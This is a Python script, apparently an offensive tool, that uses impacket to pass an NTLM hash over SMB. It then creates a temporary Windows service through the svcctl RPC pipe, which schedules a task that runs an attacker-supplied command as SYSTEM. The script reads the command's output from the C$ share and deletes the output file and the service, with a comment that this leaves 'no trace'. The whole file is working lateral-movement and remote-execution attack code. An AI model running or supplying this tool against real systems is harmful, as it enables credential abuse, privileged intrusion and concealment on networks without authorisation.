import sys
import time

from impacket.smbconnection import SMBConnection
from impacket.dcerpc.v5 import transport, scmr
from impacket.smb3structs import FILE_READ_DATA



def pth_rpc_execute(target_ip, username, ntlm_hash, command, domain="WORKGROUP"):
    """
    Establishes an SMB connection using an NTLM hash and uses
    MSRPC over the svcctl pipe to execute an administrative command.
    """
    # Impacket accepts hashes split into LM and NTLM parts.
    # We pass an empty LM part and the real NTLM hash since windows require LM:NTLM .
    lm_hash = ""
    ntlm_hash = ntlm_hash

    print(f"[*] Connecting to {target_ip} over SMB (Port 445)...")
    try:
        # 1. Establish the authenticated SMB Connection
        smb_conn = SMBConnection(target_ip, target_ip, sess_port=445)
        smb_conn.login(username, "", domain, lm_hash, ntlm_hash)
        print("[+] SMB Authentication Successful.")

    except Exception as e:
        print(f"[-] SMB Login Failed: {e}")
        return

    # Set up the MSRPC Transport Layer over the IPC$ share / svcctl pipe
    # This configures the RPC communication channel over the established SMB session
    rpc_string_binding = r'ncacn_np:%s[\pipe\svcctl]' % target_ip
    rpc_transport = transport.DCERPCTransportFactory(rpc_string_binding)
    rpc_transport.set_smb_connection(smb_conn)

    print("[*] Binding to MSRPC Service Control Manager (svcctl)...")
    try:
        dce = rpc_transport.get_dce_rpc()
        dce.connect()
        dce.bind(scmr.MSRPC_UUID_SCMR)  # Direct UUID binding for the SCM service
        print("[+] MSRPC Bind Successful.")
    except Exception as e:
        print(f"[-] MSRPC Binding Failed: {e}")
        return

    # Perform RPC Operations to Execute the Command
    try:
        # Operation A: Open the Service Control Manager
        print("[*] Requesting Service Control Manager Handle...")
        scm_handle = scmr.hROpenSCManagerW(dce)['lpScHandle']

        # Format the command string so it runs via cmd.exe and exits cleanly
        output_file = r"C:\Windows\Temp\out.txt"
        full_command_payload =  f'cmd.exe /c schtasks /create /f /tn "RunCommand" /ru "SYSTEM" /sc once /st 00:00 /tr "cmd.exe /c {command} > {output_file} 2>&1" && schtasks /run /tn "RunCommand"'

        service_name = "TempAdminService"

        # Operation B: Create a temporary service containing our command payload
        print(f"[*] Creating temporary service '{service_name}'...")
        service_handle = scmr.hRCreateServiceW(
            dce,
            scm_handle,
            service_name,
            service_name,
            lpBinaryPathName=full_command_payload
        )['lpServiceHandle']

        # Operation C: Start the service (This forces Windows to execute the binary path)
        print("[*] Starting service to trigger command execution...")
        try:
            scmr.hRStartServiceW(dce, service_handle)

        except Exception:
            # Windows services expect a specific network response loop.
            # Spawning a standard executable like cmd.exe breaks this expectation,
            # causing Windows to return an error. The command still executes successfully.
            pass
        print("[*] Waiting for target to finish writing output...")
        print("[*] Fetching command output...")
        time.sleep(2)
        try:
            # Open the file via the C$ administrative share
            tid = smb_conn.connectTree('C$')
            remote_file_path = r"Windows/Temp/out.txt"
            file_handle = smb_conn.openFile(tid, remote_file_path, desiredAccess=FILE_READ_DATA)

            # Read the data
            output_data = smb_conn.readFile(tid, file_handle)
            print("\n--- COMMAND OUTPUT ---")
            print(output_data.decode('utf-8', errors='replace'))
            print("----------------------\n")

            smb_conn.closeFile(tid, file_handle)
            smb_conn.deleteFile('C$', remote_file_path)
            print("[+] File have been Deleted successfully!") # optional if you want no trace


        except Exception as e:
            print(f"[-] Could not retrieve output file: {e}")



        # deleting the temporary service registry entry
        print("[*] Cleaning up temporary service...")
        scmr.hRDeleteService(dce, service_handle)



        # Close handles cleanly
        scmr.hRCloseServiceHandle(dce, service_handle)
        scmr.hRCloseServiceHandle(dce, scm_handle)
        dce.disconnect()
        print("[+] RPC Execution Sequence Complete.")

    except Exception as rpc_err:
        print(f"[-] RPC Operation Error: {rpc_err}")


if __name__ == "__main__":
    #Enter  target ip, username, hash, and cmd to execute
    pth_rpc_execute(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
















